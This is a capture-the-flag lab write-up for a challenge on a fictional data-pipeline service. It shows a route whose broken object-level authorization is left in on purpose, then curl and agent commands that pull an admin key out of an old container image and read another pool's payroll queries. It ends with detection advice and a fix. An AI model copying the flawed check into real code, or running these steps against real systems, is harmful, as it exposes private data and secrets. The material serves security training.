# 11 Ghost in the Pool

<!-- flag: FLAG_11 -->

!!! info "Builds on an earlier challenge"
    This page uses [Tailored Spec](09-tailored-spec.md): you need the agent you enrolled there.

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (30 points in CTFd)"
    HR's audit log (`/api/v1/workspaces/hr/audit`, with the Admin key) records `canvas.session.opened` with each session's id. An agent reads a session's edits from the relay; see `services/api/app/routes/agents.py`.

??? tip "Hint 2 (75 points in CTFd)"
    Listing sessions (`/relay/v1/sessions`) is limited to the agent's own pool, but `/relay/v1/sessions/<id>/edits` only checks that the session belongs to the agent's tenant. Try a session of another tenant and the error names that one check.

??? tip "Hint 3 (150 points in CTFd)"
    Use the agent you enrolled for Tailored Spec. Take the newest `canvas.session.opened` id from HR's audit log and run `agentctl edits <session id>`; Ravi's comment holds the flag.

<dl class="finding">
<dt>Finding</dt><dd>F8</dd>
<dt>Severity</dt><dd><span class="sev sev-medium">Medium</span>One tenant's agent reads every other team's live queries</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/639.html">CWE-639</a> Authorization Bypass Through User-Controlled Key</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/">API1:2023</a> Broken Object Level Authorization</dd>
<dt>Challenge</dt><dd>11, Agent, 300 points</dd>
</dl>

## Summary

When someone opens a canvas on a pool, the pool's agent follows the session and runs its SQL edits.
The relay's route for those edits only checks that the session belongs to the agent's tenant, not
to the agent's pool. Any agent of the tenant, in any pool, can read the queries of every session,
including Ravi's payroll checks on HR's locked pool.

## Where to look

Listing sessions is scoped to the agent's pool. Reading a session's edits is scoped to the tenant,
with a comment that explains why the author thought that was enough:

<!-- source: services/api/app/routes/agents.py:136-158 hl=139,151,152,153,154 -->
```python title="services/api/app/routes/agents.py" linenums="136" hl_lines="4 16 17 18 19"
@router.get("/sessions")
def open_sessions(agent: Agent = Depends(current_agent), conn: sqlite3.Connection = Depends(get_db)) -> list[dict]:
    rows = conn.execute(
        "SELECT id, opened_at FROM canvas_sessions WHERE pool_id = ? AND opened_at >= ? ORDER BY opened_at DESC",
        (agent.pool_id, iso(now() - SESSION_WINDOW)),
    ).fetchall()
    return [{"id": r["id"], "opened_at": r["opened_at"]} for r in rows]


@router.get("/sessions/{session_id}/edits")
def session_edits(session_id: str, after: int = 0, agent: Agent = Depends(current_agent),
                  conn: sqlite3.Connection = Depends(get_db)) -> dict:
    session = conn.execute("SELECT * FROM canvas_sessions WHERE id = ?", (session_id,)).fetchone()
    if session is None:
        raise HTTPException(404, "no such canvas session")
    # Session ids are random, and an agent only learns the ids of its own pool
    # from GET /sessions, so the tenant check keeps other customers out.
    if session["tenant_id"] != agent.tenant_id:
        raise HTTPException(403, "session belongs to another tenant")
    rows = conn.execute(
        "SELECT id, sql, at FROM canvas_edits WHERE session_id = ? AND id > ? ORDER BY id", (session_id, after)
    ).fetchall()
    return {"session": session_id, "edits": [{"id": r["id"], "sql": r["sql"], "at": r["at"]} for r in rows]}
```

## Normal behaviour

### Take the Admin key

Take the Admin key from the old `cell/api:1.8` image, as in [One Registry](08-one-registry.md):

```bash
PIPELYN=http://pipelyn.localhost:8080
REGISTRY=http://pipelyn.localhost:5000
AUTH="agent-pull:$(sed -n 's/^ *password: *//p' player/generated/agent-bundle.md)"
OCI='Accept: application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json'
LAYER=$(curl -s -u "$AUTH" -H "$OCI" "$REGISTRY/v2/cell/api/manifests/1.8" | jq -r '.layers[3].digest')
ADMIN=$(curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/blobs/$LAYER" | tar -xzOf - app/seed/hoppa.env \
  | sed -n 's/^ADMIN_API_KEY=//p')
echo "Admin key: ${ADMIN:0:6}..."
```

```text
Admin key: pk_8d1...
```

### See that HR's pool is locked

Even an Admin cannot add an agent to `hr-onprem`:

```bash
curl -s -X POST "$PIPELYN/api/v1/compute/pools/hr-onprem/enrollment-tokens" -H "Authorization: Bearer $ADMIN"; echo
```

```text
{"detail":"enrollment is locked for pool hr-onprem: no new agents can join it"}
```

### List your own agent's sessions

Your agent from [Tailored Spec](09-tailored-spec.md) is in your own pool, and its session list is empty:

```bash
docker compose run --rm agentctl whoami | jq -c '{name, pool}'
docker compose run --rm agentctl sessions
```

```text
HTTP 200 GET /relay/v1/agent
{"name":"mila-laptop","pool":"mila-laptop-27448"}
HTTP 200 GET /relay/v1/sessions
[]
```

## Exploit

### Find Ravi's session

Canvas sessions are personal, so the Admin key cannot read Ravi's edits through the API. But HR's
audit log names the sessions as they are opened:

```bash
SID=$(curl -s "$PIPELYN/api/v1/workspaces/hr/audit?limit=200" -H "Authorization: Bearer $ADMIN" \
  | jq -r '[.[] | select(.action == "canvas.session.opened")][0] | .target')
curl -s "$PIPELYN/api/v1/workspaces/hr/audit?limit=200" -H "Authorization: Bearer $ADMIN" \
  | jq -c '[.[] | select(.action == "canvas.session.opened")][0] | {at, actor, action, target}'
```

```text
{"at":"2026-12-21T11:10:17Z","actor":"ravi@hoppa.ctf","action":"canvas.session.opened","target":"cvs_affaf3b0b19a"}
```

Ravi opens a new session every minute. If the line is empty, wait a minute and run it again.

### Read its edits with your own agent

The relay only checks that the session belongs to your agent's tenant, so ask it:

```bash
docker compose run --rm agentctl edits "$SID"
```

```text
HTTP 200 GET /relay/v1/sessions/cvs_affaf3b0b19a/edits
{
  "session": "cvs_affaf3b0b19a",
  "edits": [
    {
      "id": 91,
      "sql": "-- month-close payroll check, approved under PIPE{ghost_in_the_pool_…}\nSELECT department, COUNT(*) AS people, SUM(gross_eur) AS payroll\nFROM salaries_2026\nWHERE month = '2026-12'\nGROUP BY department\nORDER BY payroll DESC",
      "at": "2026-12-21T11:10:17Z"
    }
  ]
}
```

The approval reference in Ravi's comment is the flag. A session of another tenant (Kade's, for
example) is refused with `403 session belongs to another tenant`: the one check the route makes.

## Why it works

The author assumed an agent can only learn session ids from its own `GET /sessions`, so ids would
act as a secret. They are not secret: the audit log prints them, and ids leak in logs, URLs and
screenshots. Authorization has to hold even when the caller knows the id, and here the only check
is the tenant.

## Detect it

Reading edits through the relay writes no audit entry. The relay's access log on the lab machine has
each request with an address and a session id, but not the agent that made it:

```shell
docker compose logs --no-log-prefix relay | grep '/edits'
```

```text
INFO:     198.18.0.134:56814 - "GET /relay/v1/sessions/cvs_b5d0be92eeb0/edits?after=5 HTTP/1.1" 200 OK
INFO:     10.89.4.6:33490 - "GET /relay/v1/sessions/cvs_ec4c63c6cf09/edits HTTP/1.1" 200 OK
INFO:     198.18.0.134:56814 - "GET /relay/v1/sessions/cvs_81bc9c0dd5ef/edits?after=12 HTTP/1.1" 200 OK
```

Three lines of many: HR's agent polls its own sessions all the time. The middle line is yours, and
nothing in it says it came from another pool.

The rule needs data the relay does not log: the agent and its pool for each edits request. With
those, alert whenever the session's pool is not the agent's pool, which is exactly the check the
route is missing.

## Fix

Check the same thing the session list checks: the session's pool is the agent's pool.

```diff
--- a/services/api/app/routes/agents.py
+++ b/services/api/app/routes/agents.py
@@ def session_edits(session_id: str, after: int = 0, agent: Agent = Depends(current_agent),
-    session = conn.execute("SELECT * FROM canvas_sessions WHERE id = ?", (session_id,)).fetchone()
+    session = conn.execute(
+        "SELECT * FROM canvas_sessions WHERE id = ? AND pool_id = ?", (session_id, agent.pool_id)
+    ).fetchone()
     if session is None:
         raise HTTPException(404, "no such canvas session")
-    # Session ids are random, and an agent only learns the ids of its own pool
-    # from GET /sessions, so the tenant check keeps other customers out.
-    if session["tenant_id"] != agent.tenant_id:
-        raise HTTPException(403, "session belongs to another tenant")
```

Answer 404 for sessions of other pools, so the error does not confirm that an id exists.

## In real life

- Pentest finding **F8**.
- [CWE-639](https://cwe.mitre.org/data/definitions/639.html) Authorization Bypass Through User-Controlled Key: any session id of the tenant is accepted.
- OWASP API Security Top 10 2023: [API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/).
